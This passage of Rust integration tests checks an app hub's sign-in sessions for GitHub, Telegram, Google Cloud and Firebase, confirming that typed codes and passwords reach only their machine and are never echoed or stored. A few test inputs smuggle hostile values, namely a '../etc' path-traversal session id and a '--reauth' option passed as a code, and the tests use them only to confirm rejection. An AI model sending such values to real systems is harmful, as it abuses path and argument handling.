    let events = IntegrationResult::OwnerStepEvents { session_id: session.clone(), state: OwnerStepSessionState::Running, seq: 2, chunks, parsed, exit_code: None, error: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: events })).await;
    let polled = asked.await.unwrap().unwrap();
    assert_eq!(
        polled["output"],
        json!({
            "kind": "integration_owner_step_events",
            "session_id": session,
            "state": "running",
            "seq": 2,
            "chunks": [{ "seq": 1, "stream": "stdout", "text": "! First copy your one-time code: WXYZ-1234\n" }],
            "parsed": { "device_code": "WXYZ-1234", "qr_seq": 0, "expires_in_secs": 900 },
        }),
        "never an address that is not https"
    );

    // It ended: answered, then forgotten.
    let asked = cmd(&w, "integration.owner_step_poll", json!({ "session_id": session, "after_seq": 2 }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the last poll", order_of)).await.expect("the studio is asked");
    assert!(matches!(&order.op, IntegrationOp::OwnerStepPoll { after_seq: 2, wait_ms: 4_000, .. }), "{:?}", order.op);
    let events = IntegrationResult::OwnerStepEvents { session_id: session.clone(), state: OwnerStepSessionState::Done, seq: 3, chunks: Vec::new(), parsed: OwnerStepParsed::default(), exit_code: Some(0), error: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: events })).await;
    let polled = asked.await.unwrap().unwrap();
    assert_eq!((polled["output"]["state"].as_str(), polled["output"]["exit_code"].as_i64()), (Some("done"), Some(0)), "{polled}");
    let refused = cmd(&w, "integration.owner_step_poll", json!({ "session_id": session })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not running"), "{refused}");
    let refused = cmd(&w, "integration.owner_step_poll", json!({ "session_id": "../etc" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not a sign-in session"), "{refused}");

    // A second, called off: the cancel reaches the studio.
    let asked = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "github" }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the second start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id: second, .. } = &order.op else { panic!("{:?}", order.op) };
    let second = second.clone();
    assert_ne!(second, session, "a new id for each");
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: second.clone() } })).await;
    asked.await.unwrap().unwrap();
    let asked = cmd(&w, "integration.owner_step_cancel", json!({ "session_id": second }));
    let order = w.studio_answers(IntegrationResult::OwnerStepCancelled { session_id: second.clone(), cancelled: true }).await;
    assert_eq!(order.op, IntegrationOp::OwnerStepCancel { session_id: second.clone() });
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step_cancelled", "session_id": second, "cancelled": true }));
    let refused = cmd(&w, "integration.owner_step_poll", json!({ "session_id": second })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not running"), "{refused}");

    // A machine away: its session ends as failed, never waits.
    let asked = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "github" }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the third start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id: third, .. } = &order.op else { panic!("{:?}", order.op) };
    let third = third.clone();
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: third.clone() } })).await;
    asked.await.unwrap().unwrap();
    let World { _scratch: scratch, hub, client: _client, laptop: _laptop, studio: gone, .. } = w;
    gone.close().await;
    let mut ended = Value::Null;
    for _ in 0..50 {
        let mut client = hub.client();
        let args = json!({ "session_id": third, "wait_ms": 0 });
        ended = tokio::task::spawn_blocking(move || client.cmd("integration.owner_step_poll", args)).await.unwrap().unwrap();
        if ended["output"]["state"] == "failed" {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert_eq!(ended["output"]["state"], "failed", "{ended}");
    assert!(ended["output"]["error"].as_str().is_some_and(|why| !why.is_empty()), "{ended}");

    // Nothing of any session is in any file the hub keeps.
    for needle in [session.as_str(), second.as_str(), third.as_str(), "WXYZ-1234"] {
        assert_eq!(files_holding(&scratch.dir, needle), Vec::<PathBuf>::new(), "{needle}");
    }
}

/// The shipped Telegram manifest, copied into a world's plugins folder, on
/// a hub told nothing, which offers its sign-in in the app.
fn with_telegram_login(hub: &mut HubProcess, plugins: &Path) {
    with_telegram(plugins);
    hub.stop();
    hub.start_again();
}

/// The shipped Telegram manifest, copied into a world's plugins folder.
fn with_telegram(plugins: &Path) {
    let to = plugins.join("integrations").join("telegram");
    std::fs::create_dir_all(&to).unwrap();
    std::fs::copy(self::plugins().join("integrations/telegram/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
}

/// Telegram's sign-in (`#53416`), through the real hub: begun as the owner
/// asks (`mode`), its prompts read and answered, what is typed handed to the
/// session's own machine once and kept nowhere, said back by nothing; only
/// whoever started a session answers it, and a thread never with a password.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_telegram_sign_in_is_answered_by_its_owner_and_nothing_typed_is_kept() {
    const PHONE: &str = "+1 555 555 0100";
    const CODE: &str = "typed-code-48151";
    const PASSWORD: &str = "  correct horse battery ";
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE, INTEGRATION_TELEGRAM_AUTH_FEATURE, INTEGRATION_TELEGRAM_DEFAULT_APP_FEATURE, INTEGRATION_ISOLATE_HOME_FEATURE];
    let mut w = World::open_with("integrations-proxy-telegram", &features, Runs::Laptop, |hub, plugins, _| with_telegram_login(hub, plugins))
    .await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let catalog = {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": { "only": "node_capabilities" } }))).await.unwrap().unwrap()
    };
    let caps = &catalog["node_capabilities"][&studio];
    assert_eq!((&caps["telegram_auth"], &caps["telegram_default_app"]), (&json!(true), &json!(true)), "an official build signs in on its own app");
    w.client.done("integration.connect", json!({ "integration_id": "telegram", "default_node": studio }));
    let login = |more: Value| {
        let mut args = json!({ "integration_id": "telegram", "provider": "telegram_login" });
        args.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        args
    };
    let refused = cmd(&w, "integration.owner_step_start", login(json!({ "mode": "sms" }))).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("`qr` or `phone`"), "{refused}");

    // Begun by phone: on the machine's own app, and nothing secret sent.
    let asked = cmd(&w, "integration.owner_step_start", login(json!({ "mode": "phone" })));
    let order = tokio::time::timeout(QUICK, w.studio.until("the start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id: session, run, .. } = &order.op else { panic!("{:?}", order.op) };
    let session = session.clone();
    assert_eq!(run.telegram_auth, Some(TelegramAuthRun { mode: TelegramAuthMode::Phone }));
    assert!(run.argv.is_empty());
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: session.clone() } })).await;
    asked.await.unwrap().unwrap();

    // What it asks for comes back with its words cleaned.
    let asked = cmd(&w, "integration.owner_step_poll", json!({ "session_id": session }));
    let prompt = OwnerStepPrompt { kind: OwnerStepPromptKind::Code, seq: 2, hint: None, delivery: Some("Sent by \u{1b}[1mSMS\u{1b}[0m.\n".into()), error: None };
    w.studio_answers(IntegrationResult::OwnerStepEvents { session_id: session.clone(), state: OwnerStepSessionState::Running, seq: 2, chunks: Vec::new(), parsed: OwnerStepParsed { prompt: Some(prompt), ..OwnerStepParsed::default() }, exit_code: None, error: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["parsed"], json!({ "qr_seq": 0, "prompt": { "kind": "code", "seq": 2, "delivery": "Sent by SMS." } }));

    // Each answer reaches the machine as it was typed, and only it.
    for (kind, word, value) in [(OwnerStepPromptKind::Phone, "phone", PHONE), (OwnerStepPromptKind::Code, "code", CODE), (OwnerStepPromptKind::Password, "password", PASSWORD)] {
        let asked = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "kind": word, "value": value }));
        let order = w.studio_answers(IntegrationResult::OwnerStepInputAccepted { session_id: session.clone() }).await;
        assert_eq!(order.op, IntegrationOp::OwnerStepInput { session_id: session.clone(), kind, value: SecretString::new(value) });
        assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step_input_accepted", "session_id": session }));
    }
    // A machine that refuses one, even saying it back, is never quoted.
    let asked = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "kind": "code", "value": CODE }));
    w.studio_answers(IntegrationResult::Refused { reason: format!("no: {CODE}") }).await;
    let refused = asked.await.unwrap().unwrap_err().to_string();
    assert!(refused.contains("did not take that answer") && !refused.contains(CODE), "{refused}");

    // Nothing that is no answer is sent, nor said back.
    let long = "s3cret".repeat(100);
    for (args, words) in [
        (json!({ "session_id": session, "kind": "code", "value": "s3cret\n1" }), "one line"),
        (json!({ "session_id": session, "kind": "password", "value": long }), "longer than 512"),
        (json!({ "session_id": session, "kind": "code", "value": "" }), "empty"),
        (json!({ "session_id": session, "kind": "phone", "value": "s3cret" }), "not a phone number"),
        (json!({ "session_id": session, "kind": "pin", "value": "s3cret" }), "`kind` is"),
        (json!({ "session_id": session, "kind": "code", "value": ["s3cret"] }), "`value` is text"),
        (json!({ "session_id": "ostep_other", "kind": "code", "value": "s3cret" }), "not running"),
        // A pasted sign-in code is another sign-in's (Google Cloud's).
        (json!({ "session_id": session, "code": "s3cret" }), "takes no code"),
        (json!({ "session_id": session, "kind": "code", "value": "s3cret", "code": "s3cret" }), "takes no code"),
    ] {
        let refused = cmd(&w, "integration.owner_step_input", args).await.unwrap().unwrap_err().to_string();
        assert!(refused.contains(words) && !refused.contains("s3cret"), "{words}: {refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");

    // The owner's own session is no thread's to answer; a thread answers
    // the one it started, and never with a password.
    let said = w.refused("integration_owner_step_input", json!({ "session_id": session, "kind": "code", "value": "11111" })).await;
    assert!(said.contains("not running"), "{said}");
    let call = w.call("integration_owner_step_start", json!({ "integration_id": "telegram", "node_id": studio, "provider": "telegram_login" })).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the thread's start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id: theirs, run, .. } = &order.op else { panic!("{:?}", order.op) };
    let theirs = theirs.clone();
    assert_eq!(run.telegram_auth.map(|auth| auth.mode), Some(TelegramAuthMode::Qr), "a QR unless told");
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: theirs.clone() } })).await;
    assert_eq!(w.result(&call).await.error, None);
    let said = w.refused("integration_owner_step_input", json!({ "session_id": theirs, "kind": "password", "value": "s3cret-pass" })).await;
    assert!(said.contains("sign in from Settings") && !said.contains("s3cret"), "{said}");
    let call = w.call("integration_owner_step_input", json!({ "session_id": theirs, "kind": "phone", "value": "15555550111" })).await;
    let order = w.studio_answers(IntegrationResult::OwnerStepInputAccepted { session_id: theirs.clone() }).await;
    assert!(matches!(&order.op, IntegrationOp::OwnerStepInput { kind: OwnerStepPromptKind::Phone, .. }));
    let result = w.result(&call).await;
    assert!(result.error.is_none() && !result.content.contains("15555550111"), "{}", result.content);
    // Nor is a thread told the hint of a password it may not give.
    let call = w.call("integration_owner_step_poll", json!({ "session_id": theirs })).await;
    let prompt = OwnerStepPrompt { kind: OwnerStepPromptKind::Password, seq: 2, hint: Some("the-dogs-name".into()), delivery: None, error: None };
    w.studio_answers(IntegrationResult::OwnerStepEvents { session_id: theirs.clone(), state: OwnerStepSessionState::Running, seq: 2, chunks: Vec::new(), parsed: OwnerStepParsed { prompt: Some(prompt), ..OwnerStepParsed::default() }, exit_code: None, error: None }).await;
    let result = w.result(&call).await;
    assert!(result.error.is_none() && result.content.contains("password") && !result.content.contains("the-dogs-name"), "{}", result.content);
    let refused = cmd(&w, "integration.owner_step_input", json!({ "session_id": theirs, "kind": "code", "value": CODE })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not running"), "a thread's session is not the screen's: {refused}");

    // Nothing the owner typed, nor either session, is in any file the hub keeps.
    for needle in [PHONE, CODE, PASSWORD.trim(), session.as_str()] {
        assert_eq!(files_holding(&w._scratch.dir, needle), Vec::<PathBuf>::new(), "{needle}");
    }
}

/// The features a hub says in its welcome to a paired device whose hello
/// names `features`.
async fn welcomed(w: &World, features: &[&str]) -> Vec<String> {
    use futures_util::{SinkExt, StreamExt};
    use pill_proto::client::{ClientFrame, FeedFrame};
    use pill_sync::codec::{decode, encode, Packing};
    use tokio_tungstenite::tungstenite::Message;
    let address = w.hub.client().get("status", json!({}))["clients_address"].as_str().expect("where clients dial").to_owned();
    let token = w.hub.cli(&["device", "A phone"])["token"].as_str().expect("the device's token").to_owned();
    let (mut line, _) = tokio_tungstenite::connect_async(format!("ws://{address}")).await.expect("the feed's port");
    let hello: ClientFrame = serde_json::from_value(json!({ "t": "hello", "token": token, "features": features })).unwrap();
    line.send(Message::Binary(encode(&hello, Packing::default()).to_vec())).await.expect("the hello is sent");
    loop {
        let message = tokio::time::timeout(QUICK, line.next()).await.expect("the welcome in time").expect("the line is open").expect("a message");
        if let Message::Binary(bytes) = message {
            match decode(&bytes, 64 << 20).expect("a frame of the feed's") {
                FeedFrame::Welcome(welcome) => return welcome.features,
                FeedFrame::Bye(bye) => panic!("refused: {bye:?}"),
                _ => {}
            }
        }
    }
}

/// Telegram's sign-in in the app is offered by every hub but one told to
/// leave it out: that one never says it, even to a client that names it,
/// serves Telegram with its one way in from before, and refuses the sign-in
/// and a profile of it, asking no machine. A pasted session string, sent
/// with no way named as an older screen sends it, makes a profile all the
/// same. Told nothing, a hub says the feature and serves both.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn telegrams_in_app_sign_in_is_offered_by_every_hub_but_one_told_to_leave_it_out() {
    const OFFERED: &str = "feat:telegram_in_app_login";
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE, INTEGRATION_TELEGRAM_AUTH_FEATURE, INTEGRATION_TELEGRAM_DEFAULT_APP_FEATURE, INTEGRATION_ISOLATE_HOME_FEATURE];
    let auth_of = |catalog: Value| catalog["entries"].as_array().unwrap().iter().find(|entry| entry["id"] == "telegram").expect("Telegram is listed")["auth"].clone();
    // As a screen that draws the sign-in reads it, and as one from before.
    let read_as = |w: &World, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": args })))
    };
    let read = |w: &World| read_as(w, json!({ "draws": ["telegram_auth"] }));

    let mut w = World::open_with("integrations-proxy-telegram-hidden", &features, Runs::Laptop, |hub, plugins, _| {
        with_telegram(plugins);
        hub.stop();
        hub.set_env("PILL_FEATURES", "-telegram_in_app_login");
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    assert!(!welcomed(&w, &["app_version", OFFERED]).await.iter().any(|said| said == OFFERED));
    let auth = auth_of(read(&w).await.unwrap().unwrap());
    assert_eq!((&auth["flow"], auth.get("providers"), auth.get("legacy_provider"), auth.get("providers_label")), (&json!("api_key_guided"), None, None, None));
    assert_eq!(auth["secrets"].as_array().unwrap().iter().map(|secret| secret["key"].as_str().unwrap()).collect::<Vec<_>>(), ["api_hash", "session_string"]);
    // Nor is a thread told of it, whatever it says.
    let auth = auth_of(w.answered("integration_catalog", json!({ "setup": true, "query": "telegram" })).await);
    assert_eq!((&auth["flow"], auth.get("providers")), (&json!("api_key_guided"), None));
    w.client.done("integration.connect", json!({ "integration_id": "telegram", "default_node": studio }));
    for args in [json!({ "integration_id": "telegram", "provider": "telegram_login" }), json!({ "integration_id": "telegram", "provider": "telegram_login", "mode": "phone" })] {
        let refused = w.client.cmd("integration.owner_step_start", args).unwrap_err().to_string();
        assert!(refused.contains("does not offer Telegram's sign-in by QR code or phone yet"), "{refused}");
    }
    let refused = w.client.cmd("integration.profile_add", json!({ "integration_id": "telegram", "name": "New", "slug": "new", "provider": "telegram_login" })).unwrap_err().to_string();
    assert!(refused.contains("does not offer Telegram's sign-in"), "{refused}");
    let profile = w.client.created("integration.profile_add", json!({ "integration_id": "telegram", "name": "Pasted", "slug": "pasted", "node": studio, "fields": { "api_id": "12345" } }));
    let refused = w.client.cmd("integration.profile_update", json!({ "profile": profile, "provider": "telegram_login", "fields": {} })).unwrap_err().to_string();
    assert!(refused.contains("does not offer Telegram's sign-in"), "never moved to it either: {refused}");
    // Its two secrets go to its machine under no way in named.
    let mut client = w.hub.client();
    let session = format!("1{}", "A".repeat(200));
    let args = json!({ "integration_id": "telegram", "profile_id": profile, "secrets": { "api_hash": "0123456789abcdef0123456789abcdef", "session_string": session } });
    let asked = tokio::task::spawn_blocking(move || client.cmd("integration.profile_secret_set", args));
    let saved = vec!["TELEGRAM_API_HASH".to_owned(), "TELEGRAM_SESSION_STRING".to_owned()];
    let order = w.studio_answers(IntegrationResult::SecretsSaved { saved }).await;
    let IntegrationOp::ProfileSecretSet { secrets, .. } = &order.op else { panic!("the first thing the studio is asked: {:?}", order.op) };
    assert_eq!(secrets.0.keys().collect::<Vec<_>>(), ["TELEGRAM_API_HASH", "TELEGRAM_SESSION_STRING"]);
    assert_eq!(asked.await.unwrap().unwrap()["output"]["saved_keys"], json!(["api_hash", "session_string"]));
    drop(w);

    let mut w = World::open_with("integrations-proxy-telegram-offered", &features, Runs::Laptop, |hub, plugins, _| with_telegram_login(hub, plugins)).await;
    assert!(welcomed(&w, &["app_version"]).await.iter().any(|said| said == OFFERED), "said whether or not it is named");
    let auth = auth_of(read(&w).await.unwrap().unwrap());
    assert_eq!(auth["providers"].as_array().unwrap().iter().map(|way| way["id"].as_str().unwrap()).collect::<Vec<_>>(), ["telegram_login", "session_string"]);
    // A screen from before the sign-in cannot draw it: it is served the one
    // way in it knows, as on a hub that does not offer it.
    for args in [json!({}), json!({ "draws": [] }), json!({ "draws": "telegram_auth" }), json!({ "draws": ["something_else"] })] {
        let auth = auth_of(read_as(&w, args.clone()).await.unwrap().unwrap());
        assert_eq!((&auth["flow"], auth.get("providers"), auth.get("legacy_provider")), (&json!("api_key_guided"), None, None), "{args}");
    }
    // A thread draws nothing and says nothing of it: it is given both ways,
    // with the id and the modes its own sign-in tools take.
    let auth = auth_of(w.answered("integration_catalog", json!({ "setup": true, "query": "telegram" })).await);
    assert_eq!(auth["providers"].as_array().unwrap().iter().map(|way| way["id"].as_str().unwrap()).collect::<Vec<_>>(), ["telegram_login", "session_string"]);
    assert_eq!(auth["providers"][0]["telegram_auth"]["modes"], json!(["qr", "phone"]));
}

/// A machine from before Telegram's sign-in is told to update; one built
/// without Pill's app, that it needs an official build; neither is sent
/// anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_telegram_sign_in_goes_only_to_a_machine_that_can() {
    let before = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE, INTEGRATION_ISOLATE_HOME_FEATURE];
    for (name, more, words) in [("old", None, "from before Telegram sign-in: update Pill"), ("no-app", Some(INTEGRATION_TELEGRAM_AUTH_FEATURE), "built without Telegram sign-in. Install an official Pill build")] {
        let features: Vec<&str> = before.into_iter().chain(more).collect();
        let mut w = World::open_with(&format!("integrations-proxy-telegram-{name}"), &features, Runs::Laptop, |hub, plugins, _| with_telegram_login(hub, plugins))
        .await;
        let studio = w.studio_id.clone();
        // What each is, so its sheet says the right one before anything is
        // asked: to update Pill there, or to install an official build.
        let catalog = {
            let mut client = w.hub.client();
            tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": { "only": "node_capabilities" } }))).await.unwrap().unwrap()
        };
        let caps = &catalog["node_capabilities"][&studio];
        assert_eq!((&caps["telegram_auth"], &caps["telegram_default_app"]), (&json!(more.is_some()), &json!(false)), "{name}");
        w.client.done("integration.connect", json!({ "integration_id": "telegram", "default_node": studio }));
        let refused = w.client.cmd("integration.owner_step_start", json!({ "integration_id": "telegram", "provider": "telegram_login" })).unwrap_err();
        assert!(refused.to_string().contains(words), "{name}: {refused}");
        assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "{name}: nothing is sent it");
    }
}

/// Google Cloud and Firebase sign in with a pasted code alone
/// (`integration_code_sign_in`): a hub told not to offer it tells a thread of
/// neither, until the owner has connected one; any other, a Stable build with
/// nothing told among them, tells of both.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_agent_is_told_of_a_pasted_code_sign_in_only_where_its_owner_can_use_it() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE];
    async fn told(w: &mut World, tool: &'static str, args: Value, list: &str) -> Vec<String> {
        let said = w.answered(tool, args).await;
        let mut ids: Vec<String> = said[list].as_array().unwrap_or_else(|| panic!("{said}")).iter().filter_map(|one| one["id"].as_str()).filter(|id| ["gcp", "firebase"].contains(id)).map(str::to_owned).collect();
        ids.sort();
        ids
    }
    const TASK: &str = "list the projects in my Google Cloud account";
    for (name, told_features, both) in [("off", Some("-integration_code_sign_in"), false), ("stable", None, true)] {
        let mut w = World::open_with(&format!("integrations-proxy-told-{name}"), &features, Runs::Laptop, |hub, plugins, _| {
            with_shipped(plugins, "gcp");
            with_shipped(plugins, "firebase");
            hub.stop();
            hub.set_env("PILL_APP_VERSION", "1.0.0");
            if let Some(features) = told_features {
                hub.set_env("PILL_FEATURES", features);
            }
            hub.start_again();
        })
        .await;
        let all: &[&str] = if both { &["firebase", "gcp"] } else { &[] };
        assert_eq!(told(&mut w, "integration_catalog", json!({}), "integrations").await, all, "{name}");
        assert_eq!(told(&mut w, "integration_catalog", json!({ "query": "firebase" }), "integrations").await, if both { vec!["firebase"] } else { vec![] }, "{name}");
        assert_eq!(told(&mut w, "integration_suggest", json!({ "task": TASK }), "suggestions").await.contains(&"gcp".to_owned()), both, "{name}");
        // Connected already, before the hub stopped offering it: still told.
        let studio = w.studio_id.clone();
        w.client.done("integration.connect", json!({ "integration_id": "gcp", "default_node": studio }));
        assert_eq!(told(&mut w, "integration_catalog", json!({}), "integrations").await, if both { vec!["firebase", "gcp"] } else { vec!["gcp"] }, "{name}");
        assert!(told(&mut w, "integration_suggest", json!({ "task": TASK }), "suggestions").await.contains(&"gcp".to_owned()), "{name}");
    }
}

/// `itm_01MAFTE56ABRZE8T5AX5J95TVV`: Google Cloud's sign-in waits on the
/// studio for the code Google's page shows, Firebase's takes it in a second
/// step. Either way it is the owner's alone, checked here, handed once to
/// the machine and said back by nothing; and none of it is in any file the
/// hub keeps. A machine from before is said to be, before anything runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_ins_pasted_code_goes_once_to_its_machine_and_is_kept_nowhere() {
    const CODE: &str = "4/0AbCd-EfGh_zz9PluralZAlpha";
    let base = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE];
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let with_google = |hub: &mut HubProcess, plugins: &Path, _: &str| {
        with_shipped(plugins, "gcp");
        with_shipped(plugins, "firebase");
        hub.stop();
        hub.start_again();
    };
    {
        let mut old = World::open_with("integrations-proxy-paste-old", &base, Runs::Laptop, with_google).await;
        for id in ["gcp", "firebase"] {
            let studio = old.studio_id.clone();
            old.client.done("integration.connect", json!({ "integration_id": id, "default_node": studio }));
            let refused = cmd(&old, "integration.owner_step_start", json!({ "integration_id": id })).await.unwrap().unwrap_err();
            assert!(refused.to_string().contains("from before sign-ins finished with a code"), "{id}: {refused}");
        }
        assert!(tokio::time::timeout(Duration::from_millis(500), old.studio.until("an order", order_of)).await.is_err(), "nothing ran on the older machine");
    }

    let features: Vec<&str> = base.iter().copied().chain([INTEGRATION_OWNER_STEP_INPUT_FEATURE]).collect();
    let mut w = World::open_with("integrations-proxy-paste", &features, Runs::Laptop, with_google).await;
    let studio = w.studio_id.clone();
    for id in ["gcp", "firebase", "github"] {
        w.client.done("integration.connect", json!({ "integration_id": id, "default_node": studio }));
    }

    // Google Cloud: started with its input held open, then given its code.
    let asked = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "gcp" }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id, run, step: OwnerStep::Login, stdin_pipe: true, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["auth", "login", "--no-launch-browser", "--force"]));
    let session = session_id.clone();
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: session.clone() } })).await;
    asked.await.unwrap().unwrap();
    for bad in [json!(null), json!(""), json!("two words"), json!("--reauth"), json!(7), json!("x".repeat(4097))] {
        let refused = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "code": bad })).await.unwrap().unwrap_err();
        assert!(!refused.to_string().contains("two words"), "{refused}");
    }
    // An answer to a prompt is no code: this session asked for none.
    let refused = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "kind": "code", "value": CODE })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("paste the code") && !refused.to_string().contains(CODE), "{refused}");
    let refused = cmd(&w, "integration.owner_step_input", json!({ "session_id": "ostep_unknown", "code": CODE })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not running") && !refused.to_string().contains(CODE), "{refused}");
    let asked = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "code": format!("  {CODE}\n") }));
    let order = w.studio_answers(IntegrationResult::OwnerStepInputAccepted { session_id: session.clone() }).await;
    let IntegrationOp::OwnerStepCode { session_id, code: input } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((session_id, input.expose()), (&session, CODE), "trimmed, and nothing else of it changed");
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step_input_accepted", "session_id": session }));
    // The machine's own no (its code taken already) is the answer, never a retry.
    let asked = cmd(&w, "integration.owner_step_input", json!({ "session_id": session, "code": CODE }));
    w.studio_answers(IntegrationResult::Refused { reason: "that sign-in has its code already".into() }).await;
    assert!(asked.await.unwrap().unwrap_err().to_string().contains("its code already"));

    // A sign-in that waits for none is never sent one.
    let asked = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "github" }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id: plain, stdin_pipe: false, .. } = &order.op else { panic!("{:?}", order.op) };
    let plain = plain.clone();
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: plain.clone() } })).await;
    asked.await.unwrap().unwrap();
    let refused = cmd(&w, "integration.owner_step_input", json!({ "session_id": plain, "code": CODE })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("takes no code"), "{refused}");

    // Asked for in one step, as a screen from before pasted codes asks: told
    // to update, and nothing is sent to the studio.
    for id in ["gcp", "firebase"] {
        let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": id, "step": "login" })).await.unwrap().unwrap_err();
        assert!(refused.to_string().contains("Update Pill on this device, then try again."), "{id}: {refused}");
    }

    // A Google account is the one way in: a key's is no way of either's.
    for id in ["gcp", "firebase"] {
        let refused = cmd(&w, "integration.profile_add", json!({ "integration_id": id, "name": "Key", "slug": "key", "provider": "service_account", "capability_tier": "admin" })).await.unwrap().unwrap_err();
        assert!(refused.to_string().contains("not one of this integration's ways in"), "{id}: {refused}");
    }

    // Firebase: its second step, the placeholder left for the machine.
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "firebase", "name": "Work", "slug": "work", "capability_tier": "admin" }));
    let step = |more: Value| {
        let mut args = json!({ "integration_id": "firebase", "profile_id": "work", "step": "login_complete" });
        args.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        args
    };
    for (args, says) in [
        (step(json!({})), "paste the code"),
        (step(json!({ "code": "two words" })), "no spaces"),
        (step(json!({ "code": "--reauth" })), "starts with a dash"),
        (step(json!({ "code": CODE, "provider": "service_account" })), "under the profile's own way in"),
        (step(json!({ "code": CODE, "step": "login" })), "takes a `code`"),
        (step(json!({ "step": "login" })), "Update Pill on this device, then try again."),
